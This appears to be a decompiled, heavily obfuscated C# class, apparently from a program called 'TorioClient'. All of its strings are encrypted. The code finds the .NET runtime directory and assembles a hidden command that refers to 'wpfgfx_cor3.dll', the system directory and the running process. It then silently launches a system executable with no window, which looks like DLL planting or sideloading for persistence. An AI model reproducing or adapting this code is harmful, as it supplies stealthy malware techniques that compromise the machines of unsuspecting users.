using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.CompilerServices;
using System.Threading;
using _003CPrivateImplementationDetails_003E_007B175D55FC_002D8B95_002D4E87_002D9880_002D7E360B97F747_007D;
using TorioClient;
using ns3;

namespace ns4;

internal static class Class965
{
	internal const string @string = ".net";

	internal const string CardId = "wpfgfx_cor3.dll";

	internal static int @int;

	public static string? smethod_4591()
	{
		try
		{
			string[] array = ((AppContext.GetData(StringDecryptor.Decode_3196()) as string) ?? StringDecryptor.Decode_0()).Split(Path.PathSeparator, StringSplitOptions.RemoveEmptyEntries);
			for (int i = 0; i < array.Length; i++)
			{
				string directoryName = Path.GetDirectoryName(Path.TrimEndingDirectorySeparator(array[i]));
				if (directoryName != null && string.Equals(Path.GetFileName(Path.GetDirectoryName(directoryName)), StringDecryptor.Decode_988(), StringComparison.OrdinalIgnoreCase))
				{
					return directoryName;
				}
			}
		}
		catch (Exception ex)
		{
			MemoryManager.smethod_4230(ex, StringDecryptor.Decode_3197(), 27, StringDecryptor.Decode_3198());
		}
		return null;
	}

	public static void smethod_4592()
	{
		if (Interlocked.Exchange(ref @int, 1) != 0)
		{
			return;
		}
		try
		{
			string text = smethod_4591();
			if (text != null)
			{
				string systemDirectory = Environment.SystemDirectory;
				string fileName = Path.GetFileName(Environment.ProcessPath ?? StringDecryptor.Decode_0());
				DefaultInterpolatedStringHandler defaultInterpolatedStringHandler = new DefaultInterpolatedStringHandler(102, 4);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3199());
				defaultInterpolatedStringHandler.AppendFormatted(text);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3200());
				defaultInterpolatedStringHandler.AppendFormatted(StringDecryptor.Decode_2536());
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3201());
				defaultInterpolatedStringHandler.AppendFormatted(StringDecryptor.Decode_2536());
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3202());
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3203());
				defaultInterpolatedStringHandler.AppendFormatted(text);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_992());
				string value = defaultInterpolatedStringHandler.ToStringAndClear();
				if (fileName.Length > 0 && !App.IsDisguised)
				{
					defaultInterpolatedStringHandler = new DefaultInterpolatedStringHandler(80, 5);
					defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3204());
					defaultInterpolatedStringHandler.AppendFormatted(systemDirectory);
					defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3205());
					defaultInterpolatedStringHandler.AppendFormatted(fileName);
					defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3206());
					defaultInterpolatedStringHandler.AppendFormatted(systemDirectory);
					defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3207());
					defaultInterpolatedStringHandler.AppendFormatted(fileName);
					defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3208());
					defaultInterpolatedStringHandler.AppendFormatted(value);
					defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_49());
					value = defaultInterpolatedStringHandler.ToStringAndClear();
				}
				ProcessStartInfo processStartInfo = new ProcessStartInfo();
				processStartInfo.FileName = Path.Combine(systemDirectory, StringDecryptor.Decode_443());
				string[] obj = new string[5]
				{
					StringDecryptor.Decode_3209(),
					null,
					null,
					null,
					null
				};
				defaultInterpolatedStringHandler = new DefaultInterpolatedStringHandler(76, 3);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3210());
				defaultInterpolatedStringHandler.AppendFormatted(text);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3211());
				defaultInterpolatedStringHandler.AppendFormatted(systemDirectory);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3212());
				defaultInterpolatedStringHandler.AppendFormatted(value);
				defaultInterpolatedStringHandler.AppendLiteral(StringDecryptor.Decode_3213());
				obj[1] = defaultInterpolatedStringHandler.ToStringAndClear();
				obj[2] = StringDecryptor.Decode_3203();
				obj[3] = Path.GetDirectoryName(text);
				obj[4] = StringDecryptor.Decode_3214();
				processStartInfo.Arguments = string.Concat(obj);
				processStartInfo.WorkingDirectory = systemDirectory;
				processStartInfo.CreateNoWindow = true;
				processStartInfo.UseShellExecute = false;
				Process.Start(processStartInfo)?.Dispose();
			}
		}
		catch (Exception ex)
		{
			MemoryManager.smethod_4230(ex, StringDecryptor.Decode_3197(), 62, StringDecryptor.Decode_3215());
		}
	}
}
